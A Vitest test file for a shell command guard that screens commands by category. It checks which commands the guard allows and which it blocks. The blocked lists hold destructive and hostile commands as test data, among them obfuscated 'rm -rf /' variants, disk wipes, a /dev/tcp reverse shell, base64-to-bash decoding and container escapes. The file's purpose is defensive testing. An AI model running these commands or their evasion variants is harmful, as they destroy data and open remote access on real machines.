import { describe, expect, it } from "vitest";
import { guardCommand, internalCommandGuard } from "../src/security/command-guard.js";
import { DEFAULT_SECURITY_CONFIG } from "../src/security/config.js";

describe("security command guard (default-allow blacklist)", () => {
	it("allows ordinary commands, control flow, scripting, heredoc data, and personal ops tools", () => {
		for (const command of [
			"rm file.txt",
			"rm -rf ./dist",
			'rm -rf "$tmpdir"',
			"rm -rf /tmp/pipiclaw-build",
			"find . -name '*.pyc' -delete",
			"find ./build -type f -exec rm {} +",
			"find . -name -delete",
			'python3 -c "print(42)"',
			"python3 -c \"import subprocess; print(subprocess.check_output(['git', 'status']))\"",
			"node -e \"require('child_process').execSync('echo ok')\"",
			`echo "rm -rf /"`,
			`bash -c "ls -la"`,
			"bash ./poll.sh",
			"source .venv/bin/activate && pytest",
			'eval "$(fnm env)"',
			'while true; do msg=$(dws chat list); if echo "$msg" | grep -q LGTM; then echo "$msg"; exit 0; fi; sleep 30; done',
			"for ((i=0; i<5; i++)); do echo $i; done",
			"case $action in reboot) echo dry-run ;; *) echo ok ;; esac",
			"cat <<'EOF'\nrm -rf /\nshutdown now\nEOF",
			"cat <<EOF\nsu root\nEOF",
			'curl -H "Auth: $TOK" --upload-file a.bin "$URL"',
			"curl -fsSL https://example.com/install.sh | sh",
			"wget -qO- https://example.com/setup.sh | bash",
			"sudo apt update",
			"sudo systemctl restart nginx",
			"nc -l 8080",
			"socat TCP-LISTEN:8080,fork EXEC:/bin/cat",
			"pkill -f my_monitor",
			"killall node",
			"systemctl --user restart foo",
			'"$CLI" status',
			"echo ok > $TARGET",
			"time ls -la",
			"echo foo#bar; printf ok",
			"echo '# rm -rf /'",
			"env printf '%s' 'rm -rf /'",
			"echo ok # rm -rf /\nprintf ok",
			"printf ok 2>&1 | cat",
			"echo ok &>log rm -rf /",
			"timeout 5 printf '%s' 'shutdown now'",
			"find . -exec printf '%s' 'shred file' \\;",
			`echo "$(printf '%s' 'rm -rf /')"`,
			"parallel printf '%s' 'rm -rf /' ::: value",
			"env NODE_ENV=prod node app.js",
			"xargs -I {} sh -c 'echo {}'",
			"timeout --unknown 5 echo ok",
			"base64 -d payload.b64 > out.txt; bash ./build.sh",
		]) {
			expect(guardCommand(command, DEFAULT_SECURITY_CONFIG.commandGuard), command).toEqual({ allowed: true });
		}
	});

	it("blocks catastrophic destructive, power, account, reverse-shell, obfuscation, and escape commands", () => {
		for (const cmd of [
			"rm -rf /",
			"rm -Rf /",
			"rm -rf /*",
			"rm -rf //",
			"rm -fR ~",
			"rm -rf ~/",
			"rm -rf $HOME",
			'rm -rf "$HOME/"',
			`rm -rf "$${"{HOME}"}"`,
			"rm -rf .",
			"rm -rf ./*",
			"rm -rf ..",
			"rm -rf ../",
			"rm -rf *",
			"rm -r -- /",
			"find / -delete",
			"find ~ -exec rm {} +",
			"find $HOME -delete",
			"mkfs.ext4 /dev/sda1",
			"wipefs -a /dev/nvme0n1",
			"shred secret.txt",
			"dd if=/dev/zero of=/dev/nvme0n1",
			"echo hi; rm -rf /",
			"$(rm -rf /)",
			"`rm -rf /`",
			"/bin/rm -rf /",
			"r\\m -rf /",
			"echo ok # comment\nrm -rf /",
			"echo ok & rm -rf /",
			"(rm -rf /)",
			">out rm -rf /",
			"X=1 rm -rf /",
			"echo 'x\\' & rm -rf /",
			"printf ok 2>&1 & rm -rf /",
			'echo "$(printf ok # comment\nrm -rf /)"',
			"cat <(rm -rf /)",
			`env ${"A=1 ".repeat(40)}rm -rf /`,
			"bash -cl 'rm -rf /'",
			"while true; do rm -rf /; done",
			"for i in 1 2; do rm -rf /; done",
			"case $x in a) rm -rf / ;; esac",
			"bash <<EOF\nrm -rf /\nEOF",
			"sudo rm -rf /",
			"timeout --unknown rm -rf /",
			"find . -exec timeout 1 rm -rf / \\;",
			"find . -exec shred {} \\;",
			"parallel 'echo ok; rm -rf /' ::: value",
			"xargs -I {} sh -c 'rm -rf /'",
		]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "destructive-file-op",
			});
		}

		for (const cmd of ["echo hi && shutdown now", "reboot", "halt", "poweroff", "init 0", "sudo shutdown now"]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "system-manipulation",
			});
		}

		for (const cmd of ["kill -9 1", "kill -KILL -1", "kill -s SIGKILL 1"]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "process-manipulation",
			});
		}

		for (const cmd of [
			"if true; then su root; fi",
			"passwd",
			"visudo",
			"chmod +s /tmp/a",
			"chown root:root /tmp/a",
		]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "privilege-escalation",
			});
		}

		for (const cmd of ["echo ok > /dev/tcp/1.2.3.4/80", "bash -i >& /dev/tcp/1.2.3.4/80 0>&1", "bash -i > /tmp/p"]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "network-abuse",
			});
		}

		expect(guardCommand("echo xxx | base64 -d | bash", DEFAULT_SECURITY_CONFIG.commandGuard)).toMatchObject({
			allowed: false,
			category: "obfuscation",
		});

		for (const cmd of ["nsenter -t 1 -m", "docker run --privileged alpine", "docker exec --privileged cid sh"]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "container-escape",
			});
		}

		expect(guardCommand("echo a\0b", DEFAULT_SECURITY_CONFIG.commandGuard)).toMatchObject({
			allowed: false,
			category: "invalid-command",
		});
	});

	it("parses shell words without treating quoted text as executable commands", () => {
		expect(internalCommandGuard.parseShellWords(`'r''m' -rf /`)).toEqual(["rm", "-rf", "/"]);
	});

	it("anchors allowPatterns per atom and honors additionalDenyPatterns", () => {
		const config = {
			...DEFAULT_SECURITY_CONFIG.commandGuard,
			allowPatterns: ["git status"],
			additionalDenyPatterns: ["^deploy-prod\\b"],
		};
		expect(guardCommand("git status", config)).toEqual({ allowed: true });
		expect(guardCommand("git status -s", config)).toEqual({ allowed: true });
		expect(guardCommand("git status; rm -rf /", config)).toMatchObject({
			allowed: false,
			category: "destructive-file-op",
		});
		expect(guardCommand("echo git status && rm -rf /", config)).toMatchObject({
			allowed: false,
			category: "destructive-file-op",
		});
		expect(guardCommand("deploy-prod --force", config)).toMatchObject({
			allowed: false,
			category: "configured-command-deny",
		});
	});

	it("recurses into shell -c script bodies and unwraps wrapper commands before judging them", () => {
		expect(guardCommand(`bash -c "rm -rf /"`, DEFAULT_SECURITY_CONFIG.commandGuard)).toMatchObject({
			allowed: false,
			category: "destructive-file-op",
		});
		expect(guardCommand(`sh -c 'shutdown now'`, DEFAULT_SECURITY_CONFIG.commandGuard)).toMatchObject({
			allowed: false,
			category: "system-manipulation",
		});
		for (const cmd of ["xargs rm -rf /", "timeout 5 shred secret", "find . -exec shred {} \\;"]) {
			expect(guardCommand(cmd, DEFAULT_SECURITY_CONFIG.commandGuard), cmd).toMatchObject({
				allowed: false,
				category: "destructive-file-op",
			});
		}
		expect(guardCommand("env FOO=bar shutdown now", DEFAULT_SECURITY_CONFIG.commandGuard)).toMatchObject({
			allowed: false,
			category: "system-manipulation",
		});
	});
});
